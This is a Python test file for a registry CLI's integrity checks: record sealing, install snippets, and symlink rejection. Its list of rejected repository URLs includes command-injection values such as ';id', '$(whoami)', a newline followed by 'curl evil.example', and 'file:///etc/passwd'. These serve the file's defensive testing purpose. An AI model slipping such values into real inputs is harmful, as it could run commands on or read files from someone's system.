"""Unit & integration tests for shared /registry integrity, snippets, and sealing."""

from __future__ import annotations

import copy
import hashlib
import http.server
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
CLI_DIR = ROOT / "packages" / "cli"
SCRIPTS_DIR = ROOT / "scripts"
for _p in (str(CLI_DIR), str(SCRIPTS_DIR)):
    if _p not in sys.path:
        sys.path.insert(0, _p)

import import_public_catalog  # noqa: E402
import vc_audit  # noqa: E402
from vericrate_cli import __version__ as CLI_VERSION  # noqa: E402
from vericrate_cli.catalog_builder import build_catalog  # noqa: E402
from vericrate_cli.hashing import compute_bundle_sha256, compute_record_sha256  # noqa: E402
from vericrate_cli.installer import _try_resolve_local_source, get_item_info, install_pack, list_catalog_items  # noqa: E402
from vericrate_cli.pr_verifier import verify_pr_submissions  # noqa: E402
from vericrate_cli.registry_record import (  # noqa: E402
    ERR_INVALID_COMMIT_SHA,
    ERR_INVALID_RECORD,
    ERR_INVALID_TARGETS,
    ERR_INVALID_TRACK,
    ERR_RECORD_ALREADY_EXISTS,
    ERR_SCHEMA_VIOLATION,
    ERR_SECRETS_ACCESS_DISALLOWED,
    ERR_SYMLINK_REJECTED,
    MAX_REGISTRY_RECORD_BYTES,
    SUPPORTED_PACK_TARGETS,
    ZERO_COMMIT_SHA,
    RegistryRecordError,
    _atomic_write_utf8_lf,
    _is_registry_path_linked,
    _target_file_mode,
    build_install_snippets,
    load_registry_record_json,
    normalize_registry_repository_url,
    scan_local_manifests,
    seal_registry_record,
    seal_registry_record_file,
    validate_registry_record_integrity,
    write_registry_record_file,
)

SCHEMA_PATH = ROOT / "schemas" / "verified-item.schema.json"
SAMPLE_SHA = "a1b2c3d4e5f60718293a4b5c6d7e8f9012345678"


def _make_valid_registry_record(
    *,
    slug: str = "custom-lean-spec",
    repo_url: str = "https://github.com/external-org/different-repo-name",
    commit_sha: str = SAMPLE_SHA,
) -> dict:
    src = ROOT / "registry" / "big-descents-real-rooted.json"
    record = json.loads(src.read_text(encoding="utf-8-sig"))
    record["id"] = slug
    record["repository"]["url"] = repo_url
    record["repository"]["commit_sha"] = commit_sha
    record["verification"]["checks"]["oidc_attested"] = False
    record["payload"]["gated"] = False
    record["public_spec"]["install_command"] = f"git clone {repo_url.rstrip('/')}.git"
    record["bundle_sha256"] = compute_record_sha256(record)
    return record


def _write_record(path: Path, record: dict) -> Path:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes((json.dumps(record, indent=2, ensure_ascii=False) + "\n").encode("utf-8"))
    return path


class TestRegistryRecordModule(unittest.TestCase):
    def setUp(self) -> None:
        super().setUp()
        self._state_tmp = tempfile.TemporaryDirectory(prefix="vc-test-state-")
        self.addCleanup(self._state_tmp.cleanup)
        state_root = Path(self._state_tmp.name).resolve()
        env_patch = mock.patch.dict(
            os.environ,
            {
                "LOCALAPPDATA": str(state_root / "localappdata"),
                "XDG_STATE_HOME": str(state_root / "xdg-state"),
                "HOME": str(state_root / "home"),
                "USERPROFILE": str(state_root / "home"),
            },
            clear=False,
        )
        env_patch.start()
        self.addCleanup(env_patch.stop)
        os.environ.pop("VERICRATE_CATALOG_STATE_PATH", None)

    def test_validate_integrity_rejects_missing_or_unsafe_repository_and_recovers(self) -> None:
        base = _make_valid_registry_record()
        self.assertEqual(
            validate_registry_record_integrity(
                base, expected_slug=base["id"], schema_path=SCHEMA_PATH, check_schema=True, check_hash=True
            ),
            [],
        )

        # 1. Missing repository object -> fail -> restore -> pass
        no_repo = copy.deepcopy(base)
        no_repo.pop("repository")
        no_repo["bundle_sha256"] = compute_record_sha256(no_repo)
        codes = {e["code"] for e in validate_registry_record_integrity(no_repo, check_hash=True)}
        self.assertIn("invalid_repository_url", codes)
        self.assertIn("invalid_repository_commit_sha", codes)

        no_repo["repository"] = copy.deepcopy(base["repository"])
        no_repo["bundle_sha256"] = compute_record_sha256(no_repo)
        self.assertEqual(validate_registry_record_integrity(no_repo, check_hash=True), [])

        # 2. Unsafe repository.url cases (non-https, userinfo, whitespace, control, shell metachars, traversal)
        bad_urls = [
            "",
            "   ",
            "http://github.com/org/repo",
            "git://github.com/org/repo.git",
            "ssh://git@github.com/org/repo.git",
            "file:///etc/passwd",
            "https://user:pass@github.com/org/repo",
            "https://user@github.com/org/repo",
            "https://github.com/org/repo with space",
            "https://github.com/org/repo\ncurl evil.example",
            "https://github.com/org/repo\r\n",
            "https://github.com/org/repo\tfoo",
            "https://github.com/org/repo\x00null",
            "https://github.com/org/repo;id",
            "https://github.com/org/repo&&whoami",
            "https://github.com/org/repo|cat",
            "https://github.com/org/$(whoami)",
            "https://github.com/org/`id`",
            "https://github.com/org/repo?ref=main",
            "https://github.com/org/repo#frag",
            "https://github.com/org/repo'quote",
            'https://github.com/org/repo"dquote',
            "https://github.com/org/repo\\bs",
            "https://github.com/org/repo%20enc",
            "https://github.com/",
            "https://github.com/org/.git",
            "https://github.com/org/../escape",
            "https://github.com/org//double",
            "https://github.com/org/repo//",
            "https://github.com///",
            "https://github.com:99999/org/repo",
            "https://github.com:/org/repo",
            "https://github.com:0/org/repo",
            "https://github.com:0443/org/repo",
            "https://github.com:+443/org/repo",
            "https://github.com:4_43/org/repo",
            "https://github.com/org/re\u202epo",
        ]
        for bad_url in bad_urls:
            with self.subTest(bad_url=bad_url):
                rec = copy.deepcopy(base)
                rec["repository"]["url"] = bad_url
                rec["bundle_sha256"] = compute_record_sha256(rec)
                errs = validate_registry_record_integrity(rec, check_hash=True)
                self.assertIn("invalid_repository_url", {e["code"] for e in errs})

        # 3. Invalid commit_sha cases (including all-zero 40-hex SHA) -> fail -> fix -> pass
        self.assertEqual(ZERO_COMMIT_SHA, "0" * 40)
        for bad_sha in ("", "abc123", "A" * 40, "g" * 40, "0" * 39, "0" * 41, ZERO_COMMIT_SHA, None):
            with self.subTest(bad_sha=bad_sha):
                rec = copy.deepcopy(base)
                rec["repository"]["commit_sha"] = bad_sha
                rec["bundle_sha256"] = compute_record_sha256(rec)
                errs = validate_registry_record_integrity(rec, check_hash=True)
                self.assertIn(ERR_INVALID_COMMIT_SHA, {e["code"] for e in errs})

        # 4. Default schema path (schema_path=None) MUST also be symlink-checked
        with mock.patch(
            "vericrate_cli.registry_record._is_link_or_junction",
            side_effect=lambda p: Path(p).name == "verified-item.schema.json",
        ):
            errs_def_schema = validate_registry_record_integrity(base, check_schema=True, check_hash=True)
            self.assertIn(ERR_SYMLINK_REJECTED, {e["code"] for e in errs_def_schema})

    def test_validate_integrity_rejects_symlink_gated_filename_kind_and_tampered_sha_then_passes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            rec = _make_valid_registry_record(slug="integrity-check-spec")
            reg_file = _write_record(t / "registry" / "integrity-check-spec.json", rec)

            # 1. Symlink / NTFS junction rejection (deterministic mock + real OS link when permitted)
            with mock.patch("vericrate_cli.registry_record._is_link_or_junction", side_effect=lambda p: p == reg_file):
                errs = validate_registry_record_integrity(rec, record_path=reg_file, check_hash=True)
                self.assertIn("registry_symlink_rejected", {e["code"] for e in errs})

            sym_path = t / "registry" / "symlink-alias.json"
            try:
                os.symlink(reg_file, sym_path)
            except OSError:
                sym_path = None
            if sym_path is not None:
                try:
                    errs_real = validate_registry_record_integrity(rec, record_path=sym_path, check_hash=True)
                    self.assertIn("registry_symlink_rejected", {e["code"] for e in errs_real})
                finally:
                    sym_path.unlink(missing_ok=True)

            # 2. payload.gated == True (and non-boolean values) rejected -> False passes
            for bad_gated in (True, None, "false", 0):
                gated_rec = copy.deepcopy(rec)
                gated_rec["payload"]["gated"] = bad_gated
                gated_rec["bundle_sha256"] = compute_record_sha256(gated_rec)
                errs = validate_registry_record_integrity(gated_rec, record_path=reg_file, check_hash=True)
                self.assertIn("registry_gated_disallowed", {e["code"] for e in errs})

            # 3. filename != id rejected -> matching filename passes
            wrong_name = _write_record(t / "registry" / "wrong-filename.json", rec)
            errs_name = validate_registry_record_integrity(rec, record_path=wrong_name, check_hash=True)
            self.assertIn("slug_filename_mismatch", {e["code"] for e in errs_name})

            # 4. kind != 'registry' rejected
            wrong_kind = copy.deepcopy(rec)
            wrong_kind["kind"] = "pack"
            wrong_kind["bundle_sha256"] = compute_record_sha256(wrong_kind)
            errs_kind = validate_registry_record_integrity(wrong_kind, record_path=reg_file, check_hash=True)
            self.assertIn("invalid_registry_kind", {e["code"] for e in errs_kind})

            # 5. Tampered bundle_sha256 rejected -> re-seal via seal_registry_record_file -> passes
            tampered = copy.deepcopy(rec)
            tampered["bundle_sha256"] = "0" * 64
            _write_record(reg_file, tampered)
            errs_sha = validate_registry_record_integrity(tampered, record_path=reg_file, check_hash=True)
            self.assertIn("record_sha256_mismatch", {e["code"] for e in errs_sha})

            sealed = seal_registry_record_file(reg_file, schema_path=SCHEMA_PATH, write=True)
            self.assertTrue(sealed["ok"])
            self.assertTrue(sealed["changed"])
            self.assertTrue(sealed["written"])
            reloaded = json.loads(reg_file.read_text(encoding="utf-8"))
            self.assertEqual(
                validate_registry_record_integrity(
                    reloaded, record_path=reg_file, schema_path=SCHEMA_PATH, check_schema=True, check_hash=True
                ),
                [],
            )

    def test_build_install_snippets_blocks_kpcpark_fallback_dedupes_dot_git_and_handles_repo_name_ne_slug(self) -> None:
        # 1. Missing repository / url MUST raise ValueError (zero kpcpark default fallback)
        for bad_item in (
            {"id": "missing-repo-spec", "kind": "registry"},
            {"id": "missing-repo-spec", "kind": "registry", "repository": {}},
            {"id": "missing-repo-spec", "kind": "registry", "repository": {"url": "", "commit_sha": SAMPLE_SHA}},
            {
                "id": "missing-repo-spec",
                "kind": "registry",
                "repository": {"url": "https://github.com/otherorg/repo", "commit_sha": ""},
            },
            {
                "id": "zero-sha-spec",
                "kind": "registry",
                "repository": {"url": "https://github.com/otherorg/repo", "commit_sha": ZERO_COMMIT_SHA},
            },
            {
                "id": "missing-repo-spec",
                "kind": "registry",
                "repository": {"url": "https://github.com/otherorg/repo;evil", "commit_sha": SAMPLE_SHA},
            },
            {
                "id": "gated-registry-spec",
                "kind": "registry",
                "payload": {"gated": True},
                "repository": {"url": "https://github.com/otherorg/repo", "commit_sha": SAMPLE_SHA},
            },
        ):
            with self.subTest(bad_item=bad_item):
                with self.assertRaises(ValueError) as ctx:
                    build_install_snippets(bad_item)
                self.assertNotIn("github.com/kpcpark", str(ctx.exception))

        # 2. Repo name != slug + duplicate .git / trailing slash normalization
        variants = [
            "https://github.com/otherorg/upstream-lean-repo",
            "https://github.com/otherorg/upstream-lean-repo/",
            "https://github.com/otherorg/upstream-lean-repo.git",
            "https://github.com/otherorg/upstream-lean-repo.git/",
            "https://github.com/otherorg/upstream-lean-repo.git.git",
        ]
        expected_lean4 = (
            "git clone https://github.com/otherorg/upstream-lean-repo.git custom-registry-slug "
            f"&& cd custom-registry-slug && git checkout {SAMPLE_SHA} && uvx vericrate check lean ."
        )
        for url in variants:
            with self.subTest(url=url):
                self.assertEqual(
                    normalize_registry_repository_url(url),
                    "https://github.com/otherorg/upstream-lean-repo",
                )
                snippets = build_install_snippets(
                    {
                        "id": "custom-registry-slug",
                        "kind": "registry",
                        "repository": {"url": url, "commit_sha": SAMPLE_SHA},
                    }
                )
                self.assertEqual(snippets["lean4"], expected_lean4)
                self.assertNotIn(".git.git", snippets["lean4"])
                self.assertEqual(snippets["mcp"], "uvx vericrate add custom-registry-slug --target mcp")

        # 3. Pack items (free vs gated)
        free_pack_snippets = build_install_snippets(
            {"id": "demo-pack", "kind": "pack", "payload": {"gated": False}}
        )
        self.assertEqual(free_pack_snippets["claude"], "uvx vericrate add demo-pack --target claude")
        self.assertNotIn("--license-token", free_pack_snippets["claude"])

        gated_pack_snippets = build_install_snippets(
            {"id": "pro-pack", "kind": "pack", "payload": {"gated": True}}
        )
        self.assertEqual(
            gated_pack_snippets["claude"],
            "uvx vericrate add pro-pack --target claude --license-token <YOUR_TOKEN>",
        )
        self.assertEqual(gated_pack_snippets["mcp"], "uvx vericrate add pro-pack --target mcp")

    def test_seal_registry_record_file_idempotency_dry_run_and_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            rec = _make_valid_registry_record(slug="seal-unit-spec")
            rec["bundle_sha256"] = "0" * 64
            reg_file = _write_record(t / "seal-unit-spec.json", rec)
            orig_bytes = reg_file.read_bytes()

            # Dry run (write=False) computes fresh SHA without touching file
            dry = seal_registry_record_file(reg_file, schema_path=SCHEMA_PATH, write=False)
            self.assertTrue(dry["ok"])
            self.assertTrue(dry["changed"])
            self.assertFalse(dry["written"])
            self.assertEqual(reg_file.read_bytes(), orig_bytes)

            # Live seal writes UTF-8 LF without BOM
            first = seal_registry_record_file(reg_file, schema_path=SCHEMA_PATH, write=True)
            self.assertTrue(first["ok"])
            self.assertTrue(first["changed"])
            self.assertTrue(first["written"])
            self.assertEqual(first["bundle_sha256"], dry["bundle_sha256"])
            sealed_bytes = reg_file.read_bytes()
            self.assertFalse(sealed_bytes.startswith(b"\xef\xbb\xbf"))
            self.assertNotIn(b"\r", sealed_bytes)

            # Second seal is strictly idempotent
            second = seal_registry_record_file(reg_file, schema_path=SCHEMA_PATH, write=True)
            self.assertTrue(second["ok"])
            self.assertFalse(second["changed"])
            self.assertFalse(second["written"])

            # Symlink fails closed without writing
            with mock.patch("vericrate_cli.registry_record._is_link_or_junction", side_effect=lambda p: p == reg_file):
                with self.assertRaises(ValueError):
                    seal_registry_record_file(reg_file, schema_path=SCHEMA_PATH, write=True)

            # Invalid gated record fails closed without mutating disk
            bad_rec = _make_valid_registry_record(slug="bad-seal-spec")
            bad_rec["payload"]["gated"] = True
            bad_file = _write_record(t / "bad-seal-spec.json", bad_rec)
            bad_orig = bad_file.read_bytes()
            with self.assertRaises(ValueError):
                seal_registry_record_file(bad_file, schema_path=SCHEMA_PATH, write=True)
            self.assertEqual(bad_file.read_bytes(), bad_orig)

    def test_unified_enforcement_across_catalog_builder_pr_verifier_installer_and_vc_audit(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)
            repo = t / "repo"
            shutil.copytree(ROOT / "schemas", repo / "schemas")
            (repo / "packages" / "cli" / "vericrate_cli").mkdir(parents=True)
            (repo / "packages" / "cli" / "vericrate_cli" / "__init__.py").write_text(
                f'__version__ = "{CLI_VERSION}"\n', encoding="utf-8"
            )
            (repo / "packages" / "mcp").mkdir(parents=True)

            slug = "external-lean-spec"
            repo_url = "https://github.com/otherorg/nonmatching-repo.git"
            valid_rec = _make_valid_registry_record(slug=slug, repo_url=repo_url, commit_sha=SAMPLE_SHA)
            reg_file = _write_record(repo / "registry" / f"{slug}.json", valid_rec)

            # Build baseline valid catalog + fallback so vc_audit has a baseline
            out_dir = repo / "public"
            b_ok = build_catalog(repo, out_dir=out_dir, schema_path=SCHEMA_PATH)
            self.assertTrue(b_ok["ok"], b_ok)
            cat_bytes = (out_dir / "catalog.json").read_bytes()
            (repo / "packages" / "mcp" / "catalog.fallback.json").write_bytes(cat_bytes)

            # Verify unified snippet on catalog.json & installer.get_item_info (repo name != slug, no .git.git)
            expected_lean4 = (
                "git clone https://github.com/otherorg/nonmatching-repo.git external-lean-spec "
                f"&& cd external-lean-spec && git checkout {SAMPLE_SHA} && uvx vericrate check lean ."
            )
            cat_doc = json.loads(cat_bytes.decode("utf-8"))
            self.assertEqual(cat_doc["items"][0]["install_snippets"]["lean4"], expected_lean4)

            info_res = get_item_info(slug, source_root=repo)
            self.assertEqual(info_res["install_snippets"]["lean4"], expected_lean4)
            self.assertEqual(info_res["install_command"], expected_lean4)

            # All 4 surfaces PASS on clean record
            pr_ok = verify_pr_submissions(repo, [f"registry/{slug}.json"], schema_path=SCHEMA_PATH)
            self.assertTrue(pr_ok["ok"], pr_ok)
            dest_ok = t / "dest-ok"
            dest_ok.mkdir()
            add_ok = install_pack(slug, "mcp", dest_dir=dest_ok, source_root=repo)
            self.assertTrue(add_ok["ok"], add_ok)
            audit_ok = vc_audit.check_mcp_fallback_parity(repo)
            self.assertEqual(audit_ok["status"], "PASS", audit_ok)

            # Now test fail -> fix across ALL 4 surfaces for tampered SHA, gated=True, missing repo, bad URL
            def _assert_all_four_fail() -> None:
                b_bad = build_catalog(repo, out_dir=t / "bad-out", schema_path=SCHEMA_PATH)
                self.assertFalse(b_bad["ok"])
                pr_bad = verify_pr_submissions(repo, [f"registry/{slug}.json"], schema_path=SCHEMA_PATH)
                self.assertFalse(pr_bad["ok"])
                dest_bad = t / "dest-bad"
                dest_bad.mkdir(exist_ok=True)
                with self.assertRaises(ValueError):
                    install_pack(slug, "mcp", dest_dir=dest_bad, source_root=repo)
                audit_bad = vc_audit.check_mcp_fallback_parity(repo)
                self.assertEqual(audit_bad["status"], "FAIL")

            # Case A: Tampered bundle_sha256
            tampered = copy.deepcopy(valid_rec)
            tampered["bundle_sha256"] = "f" * 64
            _write_record(reg_file, tampered)
            _assert_all_four_fail()

            # Case B: payload.gated = True (even with freshly re-computed SHA)
            gated = copy.deepcopy(valid_rec)
            gated["payload"]["gated"] = True
            gated["bundle_sha256"] = compute_record_sha256(gated)
            _write_record(reg_file, gated)
            _assert_all_four_fail()

            # Case C: Missing repository object (even with freshly re-computed SHA)
            no_repo = copy.deepcopy(valid_rec)
            no_repo.pop("repository")
            no_repo["bundle_sha256"] = compute_record_sha256(no_repo)
            _write_record(reg_file, no_repo)
            _assert_all_four_fail()

            # Case D: Shell-injection repository.url (even with freshly re-computed SHA)
            bad_url_rec = copy.deepcopy(valid_rec)
            bad_url_rec["repository"]["url"] = "https://github.com/otherorg/repo;touch_pwned"
            bad_url_rec["bundle_sha256"] = compute_record_sha256(bad_url_rec)
            _write_record(reg_file, bad_url_rec)
            _assert_all_four_fail()

            # Case E: Symlinked registry file rejected across all 4 surfaces
            _write_record(reg_file, valid_rec)
            is_reg_link = lambda p: Path(p) == reg_file  # noqa: E731
            with (
                mock.patch("vericrate_cli.catalog_builder._is_link_or_junction", side_effect=is_reg_link),
                mock.patch("vericrate_cli.pr_verifier._is_link_or_junction", side_effect=is_reg_link),
                mock.patch("vericrate_cli.installer._is_link_or_junction", side_effect=is_reg_link),
                mock.patch("vc_audit._is_link_or_junction", side_effect=is_reg_link),
            ):
                _assert_all_four_fail()

            # Restore valid record -> all 4 surfaces pass again
            _write_record(reg_file, valid_rec)
            self.assertTrue(build_catalog(repo, out_dir=out_dir, schema_path=SCHEMA_PATH)["ok"])
            self.assertTrue(verify_pr_submissions(repo, [f"registry/{slug}.json"], schema_path=SCHEMA_PATH)["ok"])
            self.assertTrue(install_pack(slug, "mcp", dest_dir=dest_ok, source_root=repo)["ok"])
            self.assertEqual(vc_audit.check_mcp_fallback_parity(repo)["status"], "PASS")

    def test_live_registry_records_and_ci_workflow_invariants(self) -> None:
        reg_files = sorted((ROOT / "registry").glob("*.json"))
        self.assertGreaterEqual(len(reg_files), 29)
        for rf in reg_files:
            with self.subTest(registry=rf.name):
                data = json.loads(rf.read_text(encoding="utf-8-sig"))
                errs = validate_registry_record_integrity(
                    data,
                    record_path=rf,
                    schema_path=SCHEMA_PATH,
                    check_schema=True,
                    check_hash=True,
                )
                self.assertEqual(errs, [], f"{rf.name}: {errs}")
                snippets = build_install_snippets(data)
                slug = data["id"]
                self.assertIn(f" {slug} && cd {slug} && git checkout {data['repository']['commit_sha']} ", snippets["lean4"])
                self.assertNotIn(".git.git", snippets["lean4"])

        ci_text = (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
        self.assertIn("validate_registry_record_integrity", ci_text)
        self.assertIn("_is_link_or_junction(reg_dir)", ci_text)
        self.assertIn("packages/mcp/catalog.fallback.json", ci_text)
        self.assertIn("plugins/vericrate/scripts/catalog.fallback.json", ci_text)

    def test_directory_link_bypass_spoofed_pack_kind_and_malformed_registry_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)

            # 1. Real OS symlink (POSIX) or NTFS junction (Windows) as registry/ directory fails closed everywhere
            outside = t / "outside-registry"
            outside.mkdir()
            j_slug = "junction-dir-spec"
            j_rec = _make_valid_registry_record(slug=j_slug)
            _write_record(outside / f"{j_slug}.json", j_rec)

            repo = t / "repo-dirlink"
            shutil.copytree(ROOT / "schemas", repo / "schemas")
            (repo / "packages" / "cli" / "vericrate_cli").mkdir(parents=True)
            (repo / "packages" / "cli" / "vericrate_cli" / "__init__.py").write_text(
                '__version__ = "0.3.3"\n', encoding="utf-8"
            )
            (repo / "packages" / "mcp").mkdir(parents=True)
            (repo / "packages" / "mcp" / "catalog.fallback.json").write_text(
                '{"generated_at":"2026-12-26T00:00:00Z","items":[]}\n', encoding="utf-8"
            )

            reg_link = repo / "registry"
            if os.name == "nt":
                subprocess.check_call(
                    ["cmd", "/c", "mklink", "/J", str(reg_link), str(outside)],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
            else:
                os.symlink(outside, reg_link)

            try:
                linked_file = reg_link / f"{j_slug}.json"
                errs = validate_registry_record_integrity(j_rec, record_path=linked_file, check_hash=True)
                self.assertIn("registry_symlink_rejected", {e["code"] for e in errs})

                with self.assertRaises(ValueError):
                    seal_registry_record_file(linked_file, schema_path=SCHEMA_PATH, write=False)

                self.assertFalse(build_catalog(repo, out_dir=t / "out-link", schema_path=SCHEMA_PATH)["ok"])
                self.assertFalse(
                    verify_pr_submissions(repo, [f"registry/{j_slug}.json"], schema_path=SCHEMA_PATH)["ok"]
                )
                pr_dir_only = verify_pr_submissions(repo, ["registry"], schema_path=SCHEMA_PATH)
                self.assertFalse(pr_dir_only["ok"])
                self.assertTrue(pr_dir_only["global_errors"])

                dest_link = t / "dest-link"
                dest_link.mkdir()
                with self.assertRaises(ValueError):
                    install_pack(j_slug, "mcp", dest_dir=dest_link, source_root=repo)
                with self.assertRaises(ValueError):
                    get_item_info(j_slug, source_root=repo)
                with self.assertRaises(ValueError):
                    list_catalog_items(source_root=repo)
                self.assertEqual(vc_audit.check_mcp_fallback_parity(repo)["status"], "FAIL")
            finally:
                if os.name == "nt":
                    os.rmdir(reg_link)
                else:
                    reg_link.unlink()

            # 2. Spoofed kind='registry' or bogus kind inside packs/<slug>/vericrate.json fails closed on mcp add
            repo_spoof = t / "repo-spoof"
            shutil.copytree(ROOT / "schemas", repo_spoof / "schemas")
            for spoof_slug, spoof_kind in (("spoof-reg-in-packs", "registry"), ("bogus-kind-pack", "bogus")):
                pdir = repo_spoof / "packs" / spoof_slug
                pdir.mkdir(parents=True)
                rec_s = _make_valid_registry_record(slug=spoof_slug)
                rec_s["kind"] = spoof_kind
                _write_record(pdir / "vericrate.json", rec_s)
                dest_s = t / f"dest-{spoof_slug}"
                dest_s.mkdir()
                with self.assertRaises(ValueError):
                    install_pack(spoof_slug, "mcp", dest_dir=dest_s, source_root=repo_spoof)

            # 3. Non-dict JSON ([]), invalid JSON, and schema-invalid minimal registry JSON fail cleanly
            repo_mal = t / "repo-malformed"
            shutil.copytree(ROOT / "schemas", repo_mal / "schemas")
            (repo_mal / "registry").mkdir()
            (repo_mal / "registry" / "array-spec.json").write_text("[]\n", encoding="utf-8")
            (repo_mal / "registry" / "broken-json.json").write_text("{not-json\n", encoding="utf-8")
            min_rec = {
                "id": "minimal-spec",
                "kind": "registry",
                "payload": {"gated": False},
                "repository": {"url": "https://github.com/otherorg/repo", "commit_sha": SAMPLE_SHA},
            }
            min_rec["bundle_sha256"] = compute_record_sha256(min_rec)
            _write_record(repo_mal / "registry" / "minimal-spec.json", min_rec)
            good_rec = _make_valid_registry_record(slug="good-local-spec")
            _write_record(repo_mal / "registry" / "good-local-spec.json", good_rec)

            dest_mal = t / "dest-mal"
            dest_mal.mkdir()
            with self.assertRaises(ValueError):
                install_pack("array-spec", "mcp", dest_dir=dest_mal, source_root=repo_mal)
            with self.assertRaises(ValueError):
                install_pack("minimal-spec", "mcp", dest_dir=dest_mal, source_root=repo_mal)
            listed = list_catalog_items(source_root=repo_mal)
            self.assertEqual([it["id"] for it in listed["items"]], ["good-local-spec"])
            with self.assertRaises(FileNotFoundError):
                get_item_info("minimal-spec", source_root=repo_mal)

            # 4. Boolean tier_reached in pr_verifier is rejected and never coerced to Tier 1
            bool_rec = _make_valid_registry_record(slug="bool-tier-spec")
            bool_rec["verification"]["tier_reached"] = True
            bool_rec["bundle_sha256"] = compute_record_sha256(bool_rec)
            _write_record(repo_mal / "registry" / "bool-tier-spec.json", bool_rec)
            pr_bool = verify_pr_submissions(repo_mal, ["registry/bool-tier-spec.json"], schema_path=SCHEMA_PATH)
            self.assertFalse(pr_bool["ok"])
            self.assertEqual(pr_bool["records"][0]["tier_reached"], 0)

    def test_part2_api_seal_write_posix_mode_needs_write_and_toctou_guards(self) -> None:
        self.assertEqual(SUPPORTED_PACK_TARGETS, ("claude", "cursor", "codex", "antigravity", "mcp"))
        self.assertEqual(_target_file_mode(None), 0o644)
        self.assertEqual(_target_file_mode(0o640), 0o640)
        self.assertEqual(_target_file_mode(0o755), 0o644)
        self.assertEqual(_target_file_mode(0o400), 0o600)

        with tempfile.TemporaryDirectory() as tmp:
            t = Path(tmp)

            # 1. Pure in-memory seal_registry_record never mutates caller's dict on success or failure
            caller_rec = _make_valid_registry_record(slug="pure-seal-spec")
            caller_rec["bundle_sha256"] = "0" * 64
            orig_snapshot = copy.deepcopy(caller_rec)
            sealed, new_sha = seal_registry_record(caller_rec, expected_slug="pure-seal-spec", schema_path=SCHEMA_PATH)
            self.assertEqual(caller_rec, orig_snapshot)
            self.assertEqual(sealed["bundle_sha256"], new_sha)
            self.assertNotEqual(new_sha, "0" * 64)

            bad_caller = copy.deepcopy(caller_rec)
            bad_caller["payload"]["gated"] = True
            bad_snap = copy.deepcopy(bad_caller)
            with self.assertRaises(RegistryRecordError) as ctx_err:
                seal_registry_record(bad_caller, expected_slug="pure-seal-spec", schema_path=SCHEMA_PATH)
            self.assertIsInstance(ctx_err.exception, ValueError)
            self.assertEqual(bad_caller, bad_snap)
            self.assertTrue(any(f["code"] == "registry_gated_disallowed" for f in ctx_err.exception.findings))

            # 2. write_registry_record_file: dry-run, create, refuse overwrite without force, force overwrite & idempotency
            target_path = t / "new-dir" / "pure-seal-spec.json"
            dry_w = write_registry_record_file(target_path, caller_rec, schema_path=SCHEMA_PATH, force=False, write=False)
            self.assertTrue(dry_w["ok"] and dry_w["changed"] and dry_w["needs_write"])
            self.assertFalse(dry_w["written"])
            self.assertIsNone(dry_w["previous_sha256"])
            self.assertFalse(target_path.exists())
            self.assertFalse(target_path.parent.exists())

            created = write_registry_record_file(target_path, caller_rec, schema_path=SCHEMA_PATH, force=False, write=True)
            self.assertTrue(created["ok"] and created["changed"] and created["needs_write"] and created["written"])
            self.assertTrue(target_path.is_file())
            if os.name != "nt":
                self.assertEqual(stat.S_IMODE(os.lstat(target_path).st_mode), 0o644)

            # Refuse overwrite unless force=True
            with self.assertRaises(RegistryRecordError) as ctx_exists:
                write_registry_record_file(target_path, caller_rec, schema_path=SCHEMA_PATH, force=False, write=True)
            self.assertEqual(ctx_exists.exception.findings[0]["code"], ERR_RECORD_ALREADY_EXISTS)

            # Idempotent with force=True when bytes already match
            idem = write_registry_record_file(target_path, caller_rec, schema_path=SCHEMA_PATH, force=True, write=True)
            self.assertTrue(idem["ok"])
            self.assertFalse(idem["changed"])
            self.assertFalse(idem["needs_write"])
            self.assertFalse(idem["written"])
            self.assertEqual(idem["previous_sha256"], new_sha)

            # Force overwrite with modified summary updates file & reports previous_sha256
            updated_rec = copy.deepcopy(caller_rec)
            updated_rec["summary"] = "Updated formalization summary for force-overwrite verification test."
            forced = write_registry_record_file(target_path, updated_rec, schema_path=SCHEMA_PATH, force=True, write=True)
            self.assertTrue(forced["ok"] and forced["changed"] and forced["needs_write"] and forced["written"])
            self.assertEqual(forced["previous_sha256"], new_sha)
            self.assertNotEqual(forced["bundle_sha256"], new_sha)

            # 3. seal_registry_record_file reports needs_write=True for CRLF/BOM even when SHA is unchanged
            crlf_bytes = b"\xef\xbb\xbf" + target_path.read_bytes().replace(b"\n", b"\r\n")
            target_path.write_bytes(crlf_bytes)
            dry_crlf = seal_registry_record_file(target_path, schema_path=SCHEMA_PATH, write=False)
            self.assertFalse(dry_crlf["changed"])
            self.assertTrue(dry_crlf["needs_write"])
            self.assertFalse(dry_crlf["written"])
            fix_crlf = seal_registry_record_file(target_path, schema_path=SCHEMA_PATH, write=True)
            self.assertFalse(fix_crlf["changed"])
            self.assertTrue(fix_crlf["needs_write"])
            self.assertTrue(fix_crlf["written"])
            self.assertNotIn(b"\r", target_path.read_bytes())
            self.assertFalse(target_path.read_bytes().startswith(b"\xef\xbb\xbf"))
            re_seal = seal_registry_record_file(target_path, schema_path=SCHEMA_PATH, write=True)
            self.assertFalse(re_seal["changed"])
            self.assertFalse(re_seal["needs_write"])
            self.assertFalse(re_seal["written"])

            # 4. POSIX os.chmod preserves non-executable mode (and applies 0o644 on new files)
            chmod_calls: list[tuple[Path, int]] = []
            real_lstat = os.lstat
            mode_file = t / "mode-check-spec.json"
            with (
                mock.patch("vericrate_cli.registry_record._is_posix", return_value=True),
                mock.patch(
                    "vericrate_cli.registry_record.os.chmod",
                    side_effect=lambda p, m: chmod_calls.append((Path(p), m)),
                ),
            ):
                _atomic_write_utf8_lf(mode_file, '{"ok": true}\n')
                self.assertEqual(chmod_calls[-1][1], 0o644)
                st_0640 = mock.Mock(
                    st_mode=stat.S_IFREG | 0o640,
                    st_file_attributes=0,
                    st_reparse_tag=0,
                )
                with mock.patch(
                    "vericrate_cli.registry_record.os.lstat",
                    side_effect=lambda p: st_0640 if Path(p) == mode_file else real_lstat(p),
                ):
